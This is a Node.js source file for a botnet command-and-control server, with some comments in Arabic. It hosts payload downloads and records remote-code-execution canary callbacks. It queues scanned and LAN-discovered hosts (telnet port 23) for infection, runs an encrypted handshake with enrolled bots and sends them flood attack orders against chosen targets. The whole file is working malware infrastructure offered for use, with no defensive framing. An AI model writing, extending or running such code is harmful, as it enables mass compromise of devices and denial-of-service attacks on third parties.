const express = require('express');
const http = require('http');
const net = require('net');
const crypto = require('crypto');
const fs = require('fs');
const path = require('path');
const db = require('./db');
const C = require('./crypto');
const { PSK } = require('./psk');
const { PORT, BOT_PORT, API, PUB } = require('./consts');
require('./collector');

const online = new Map();
const app = express();
app.disable('x-powered-by');
app.use(express.json({ limit: '1mb' }));
app.use(express.static(path.join(__dirname, 'public')));

const auth = (q, r, n) => q.get('x-token') === API ? n() : r.status(401).json({ e: 'auth' });

/* ─── payloads ─── */
app.get('/p/:a', (q, r) => {
  const a = String(q.params.a).replace(/[^a-z0-9.]/gi, '');
  const f = path.join(__dirname, 'payloads', a);
  if (!fs.existsSync(f)) return r.status(404).end();
  const st = fs.statSync(f);
  r.set('x-sz', String(st.size))
   .set('cache-control', 'no-store')
   .sendFile(f);
});

app.get('/p/:a/sha', (q, r) => {
  const a = String(q.params.a).replace(/[^a-z0-9.]/gi, '');
  const f = path.join(__dirname, 'payloads', a);
  if (!fs.existsSync(f)) return r.status(404).end();
  r.type('txt').send(crypto.createHash('sha256').update(fs.readFileSync(f)).digest('hex'));
});

/* ─── canary HTTP fallback ─── */
app.get('/k/:c', (q, r) => {
  const t = String(q.params.c).slice(0, 32);
  const ip = (q.headers['x-forwarded-for'] || q.socket.remoteAddress || '').replace('::ffff:', '').split(',')[0].trim();
  const hit = db.prepare(`UPDATE tried SET canary_ip=?, canary_ts=?, verdict='rce',
                          trust=MIN(100,trust+10)
                          WHERE canary=? AND canary_ts IS NULL`)
    .run(ip, Date.now(), t).changes;
  r.type('txt').send(hit ? 'v4' : 'dup');
});

/* ─── beacon ─── */
app.get('/c', (q, r) => {
  const ip = (q.headers['x-forwarded-for'] || q.socket.remoteAddress || '').replace('::ffff:', '').split(',')[0].trim();
  const { token, stage, arch } = q.query;
  if (!token || !/^[a-f0-9]{16,40}$/.test(token)) return r.type('txt').send('ok');
  const row = db.prepare('SELECT verdict FROM tried WHERE token=?').get(token);
  if (row) {
    if (stage === 'arch' && arch)
      db.prepare(`UPDATE tried SET arch=?, verdict=CASE WHEN verdict IN ('rce','deploy','bot') THEN verdict ELSE 'reach' END WHERE token=?`)
        .run(String(arch).slice(0, 40), token);
    if (stage === 'ping')
      db.prepare(`UPDATE tried SET verdict=CASE WHEN verdict IN ('rce','deploy','bot') THEN verdict ELSE 'reach' END WHERE token=?`).run(token);
    db.prepare('UPDATE tried SET pri=pri+1 WHERE token=?').run(token);
  }
  r.type('txt').send('ok');
});

/* ─── ingest ─── */
app.post('/api/ingest', (q, r) => {
  const { ip, port, kind, trust, banner, fp, source } = q.body;
  if (!ip || !port) return r.status(400).json({ e: 'bad' });
  const token = crypto.randomBytes(12).toString('hex');
  const pri = (source === 'lan' ? 60 : 0) + (trust > 70 ? 15 : 0);
  db.prepare(`INSERT INTO tried(ip,port,kind,token,ts,trust,banner,fp,source,pri)
              VALUES(?,?,?,?,?,?,?,?,?,?)
              ON CONFLICT(ip,port) DO UPDATE SET
                kind=excluded.kind, trust=excluded.trust, banner=excluded.banner,
                fp=excluded.fp, source=excluded.source, pri=MAX(tried.pri,excluded.pri), ts=excluded.ts`)
    .run(ip, port, kind || '-', token, Date.now(), trust || 50,
         banner || '', JSON.stringify(fp || {}), source || 'inet', pri);
  const row = db.prepare('SELECT token FROM tried WHERE ip=? AND port=?').get(ip, port);
  r.json({ token: row.token });
});

/* ─── lease (لعوامل خارجية) ─── */
app.post('/api/lease', auth, (q, r) => {
  const n = Math.min(parseInt(q.body.n) || 100, 500);
  const owner = String(q.body.owner || 'w').slice(0, 32);
  const now = Date.now();
  const ids = db.prepare(`SELECT rowid FROM tried
    WHERE verdict IN ('new','fp','reach') AND next_try<=? AND lease_until<?
    ORDER BY pri DESC, next_try ASC LIMIT ?`).all(now, now, n).map(x => x.rowid);
  if (!ids.length) return r.json([]);
  const st = db.prepare(`UPDATE tried SET lease_owner=?, lease_until=?, att=att+1
    WHERE rowid IN (${ids.map(() => '?').join(',')})
    RETURNING rowid,ip,port,kind,token,verdict,pri,trust,att`);
  r.json(st.all(owner, now + 120000, ...ids));
});

app.post('/api/verdict', auth, (q, r) => {
  const { ip, port, verdict, delay, att } = q.body;
  const d = Math.max(parseInt(delay) || 0, 0);
  const jitter = Math.floor(Math.random() * Math.max(d, 1));
  db.prepare(`UPDATE tried SET verdict=?, next_try=?, lease_until=0, att=?
              WHERE ip=? AND port=?`)
    .run(verdict || 'skip', Date.now() + jitter, parseInt(att) || 0, ip, port);
  r.json({ ok: 1 });
});

/* ─── stats / api ─── */
app.get('/api/stats', auth, (q, r) => {
  const c = s => db.prepare('SELECT COUNT(*) c FROM tried WHERE verdict=?').get(s).c;
  r.json({
    online: online.size,
    bots: db.prepare('SELECT COUNT(*) c FROM bots').get().c,
    new: c('new'), rce: c('rce'), deploy: c('deploy'),
    confirmed: c('bot'), quar: c('quarantine'),
    attacks: db.prepare('SELECT COUNT(*) c FROM attacks WHERE started>?').get(Date.now() - 864e5).c
  });
});

app.get('/api/devices', auth, (q, r) => {
  const st = q.query.verdict;
  r.json(st
    ? db.prepare('SELECT ip,port,kind,verdict,trust,arch,source FROM tried WHERE verdict=? ORDER BY ts DESC LIMIT 400').all(st)
    : db.prepare('SELECT ip,port,kind,verdict,trust,arch,source FROM tried ORDER BY ts DESC LIMIT 400').all());
});

app.get('/api/bots', auth, (q, r) =>
  r.json(db.prepare('SELECT id,ip,arch,trust,cap,last_seen FROM bots ORDER BY id DESC LIMIT 500')
    .all().map(b => ({ ...b, online: online.has(b.id) }))));

app.get('/api/attacks', auth, (q, r) =>
  r.json(db.prepare('SELECT * FROM attacks ORDER BY id DESC LIMIT 50').all()));

app.get('/api/metrics', auth, (q, r) => {
  const h = Math.floor(Date.now() / 3600000);
  r.json(db.prepare('SELECT * FROM metrics WHERE hour>=? ORDER BY hour DESC, mod').all(h - 24));
});

app.get('/api/arms', auth, (q, r) =>
  r.json(db.prepare('SELECT mod,n,w,off FROM arms').all()));

/* ─── attack ─── */
app.post('/api/attack', auth, (q, r) => {
  const { target, port, method, duration, threads, pps, count, min_cap } = q.body;
  if (!target || !port || !method) return r.status(400).json({ e: 'missing' });
  let ids = [...online.keys()];
  if (min_cap) ids = ids.filter(i => (online.get(i).cap || 0) >= min_cap);
  if (!ids.length) return r.status(409).json({ e: 'no bots' });
  ids.sort(() => Math.random() - 0.5);
  const sel = ids.slice(0, Math.min(parseInt(count) || ids.length, ids.length));
  const dur = Math.min(Math.max(parseInt(duration) || 60, 5), 3600);
  const thr = Math.min(Math.max(parseInt(threads) || 4, 1), 128);
  const line = Buffer.from(`ATTACK ${method} ${target} ${port} ${dur} ${thr} ${parseInt(pps) || 0}\n`);
  let sent = 0;
  for (const id of sel) {
    const b = online.get(id);
    if (b && !b.sock.destroyed) {
      const cl = C.seal(b.key, b.tx++, 1, line);
      const h = Buffer.alloc(5); h[0] = 0xAA; h.writeUInt32LE(cl.length, 1);
      b.sock.write(Buffer.concat([h, cl]));
      sent++;
    }
  }
  const id = db.prepare(`INSERT INTO attacks(target,port,method,duration,threads,pps,sent,started)
    VALUES(?,?,?,?,?,?,?,?)`).run(target, port, method, dur, thr, parseInt(pps) || 0, sent, Date.now()).lastInsertRowid;
  r.json({ ok: 1, id, dispatched: sent });
});

const bcast = (line) => {
  const buf = Buffer.from(line);
  for (const b of online.values()) {
    const cl = C.seal(b.key, b.tx++, 1, buf);
    const h = Buffer.alloc(5); h[0] = 0xAA; h.writeUInt32LE(cl.length, 1);
    b.sock.write(Buffer.concat([h, cl]));
  }
};
app.post('/api/kill', auth, (q, r) => { bcast('KILL\n'); r.json({ ok: 1 }); });
app.post('/api/lan', auth, (q, r) => { bcast('LAN\n'); r.json({ ok: 1 }); });
app.post('/api/cap', auth, (q, r) => {
  const { host, port } = q.body;
  bcast(`CAP ${host} ${port || 53}\n`); r.json({ ok: 1 });
});

/* ─── bot listener ─── */
const srv = http.createServer(app);
srv.listen(PORT, () => console.log(`[api] :${PORT}`));

const botSrv = net.createServer(sock => {
  sock.setNoDelay(true);
  sock.setKeepAlive(true, 30000);
  let buf = Buffer.alloc(0), state = 'HS', id = null, rx = 0;

  sock.on('data', chunk => {
    buf = Buffer.concat([buf, chunk]);
    while (buf.length >= 5) {
      if (state === 'HS') {
        if (buf[0] !== 'H') return sock.destroy();
        const hl = buf.readUInt32LE(1);
        if (buf.length < 5 + hl) return;
        const body = buf.subarray(5, 5 + hl);
        buf = buf.subarray(5 + hl);
        /* جسم: bn16 | arch16 | ver4 | pad16 | tok24 | pr28 = 104 */
        if (body.length < 104 || buf.length < 0) return sock.destroy();
        const bn = body.subarray(0, 16);
        const archRaw = body.subarray(16, 32);
        const verRaw = body.subarray(32, 36);
        const tokRaw = body.subarray(52, 76);
        const arch = archRaw.toString().replace(/\0+$/, '') || 'unk';
        const tok = tokRaw.toString().replace(/\0+$/, '');
        const pr = body.subarray(76, 104); /* 76..104 = 28 بايت */
        const exp = C.proof(body.subarray(0, 76)); /* نفس نطاق bot.c */
        if (pr.length !== 28 || !crypto.timingSafeEqual(pr, exp)) return sock.destroy();

        const sn = crypto.randomBytes(16);
        const key = C.hkdf(PSK, Buffer.concat([bn, sn]), Buffer.from('c2v4'));
        sock.write(Buffer.concat([Buffer.from('S'), sn]));

        const ip = (sock.remoteAddress || '').replace('::ffff:', '');
        const row = tok && tok !== '-'
          ? db.prepare(`SELECT rowid,ip FROM tried WHERE token=? OR (ip=? AND verdict IN ('rce','deploy','bot'))
                        ORDER BY verdict='bot' DESC LIMIT 1`).get(tok, ip)
          : null;
        id = db.prepare(`INSERT INTO bots(ip,arch,uname,pid,token,first_seen,last_seen)
          VALUES(?,?,'-',0,?,?,?)`).run(ip, arch, tok || '-', Date.now(), Date.now()).lastInsertRowid;

        if (row) {
          db.prepare(`UPDATE tried SET verdict='bot', trust=MIN(100,trust+25),
                      lease_until=0 WHERE rowid=?`).run(row.rowid);
          db.prepare('UPDATE bots SET trust=75 WHERE id=?').run(id);
        }
        online.set(id, { sock, key, tx: 0, cap: 0, trust: row ? 75 : 40 });
        console.log(`[bot+] #${id} ${ip} ${arch} claim=${!!row}`);
        state = 'DATA';
        /* تحقق claim */
        const n = crypto.randomBytes(16).toString('hex');
        const cl = C.seal(key, online.get(id).tx++, 1, Buffer.from(`CHAL ${n}\n`));
        const h = Buffer.alloc(5); h[0] = 0xAA; h.writeUInt32LE(cl.length, 1);
        sock.write(Buffer.concat([h, cl]));
        continue;
      }

      if (buf[0] !== 0xAA) return sock.destroy();
      const len = buf.readUInt32LE(1);
      if (len < 16 || len > 8192) return sock.destroy();
      if (buf.length < 5 + len) return;
      const body = buf.subarray(5, 5 + len);
      buf = buf.subarray(5 + len);
      const b = online.get(id);
      if (!b) return sock.destroy();
      const pt = C.open(b.key, rx++, 2, body);
      if (!pt) return sock.destroy();
      const line = pt.toString().trim();
      db.prepare('UPDATE bots SET last_seen=? WHERE id=?').run(Date.now(), id);
      if (line === 'P' || line === 'S' || line === 'I') continue;
      if (line.startsWith('PROOF ')) {
        const [, nn, hx] = line.split(' ');
        const bot = db.prepare('SELECT token FROM bots WHERE id=?').get(id);
        const want = crypto.createHash('sha256').update(String(bot.token) + String(nn)).digest('hex');
        if (want === hx) {
          db.prepare('UPDATE bots SET trust=MIN(100,trust+25) WHERE id=?').run(id);
          const ip2 = (sock.remoteAddress || '').replace('::ffff:', '');
          db.prepare(`UPDATE tried SET verdict='bot', trust=MIN(100,trust+25)
                      WHERE ip=? AND verdict IN ('rce','deploy')`).run(ip2);
        }
        continue;
      }
      if (line.startsWith('CAP ')) {
        b.cap = parseInt(line.slice(4)) || 0;
        db.prepare('UPDATE bots SET cap=? WHERE id=?').run(b.cap, id);
        continue;
      }
      if (line.startsWith('LAN ')) {
        const ipx = (sock.remoteAddress || '').replace('::ffff:', '');
        for (const a of line.slice(4).split(',').filter(Boolean)) {
          if (!/^\d+\.\d+\.\d+\.\d+$/.test(a)) continue;
          db.prepare(`INSERT INTO tried(ip,port,kind,token,ts,source,pri,verdict,trust)
            VALUES(?,23,'-','',?, 'lan',60,'new',45)
            ON CONFLICT(ip,port) DO UPDATE SET pri=MAX(tried.pri,60), source='lan'`).run(a, Date.now());
        }
        console.log(`[lan] ${ipx} -> ${line.slice(4).split(',').length}`);
      }
    }
  });
  sock.on('error', () => {});
  sock.on('close', () => { if (id) { online.delete(id); console.log(`[bot-] #${id}`); } });
});
botSrv.listen(BOT_PORT, () => console.log(`[bot] :${BOT_PORT}`));

setInterval(() => {
  for (const [id, b] of online) {
    const r = db.prepare('SELECT last_seen FROM bots WHERE id=?').get(id);
    if (r && Date.now() - r.last_seen > 120000) b.sock.destroy();
  }
}, 30000);

const { WebSocketServer } = require('ws');
const wss = new WebSocketServer({ server: srv, path: '/ws' });
wss.on('connection', ws => {
  const push = () => {
    if (ws.readyState !== 1) return;
    const c = s => db.prepare('SELECT COUNT(*) c FROM tried WHERE verdict=?').get(s).c;
    ws.send(JSON.stringify({ online: online.size, rce: c('rce'),
      deploy: c('deploy'), bot: c('bot'), quar: c('quarantine') }));
  };
  push(); const iv = setInterval(push, 2500); ws.on('close', () => clearInterval(iv));
});
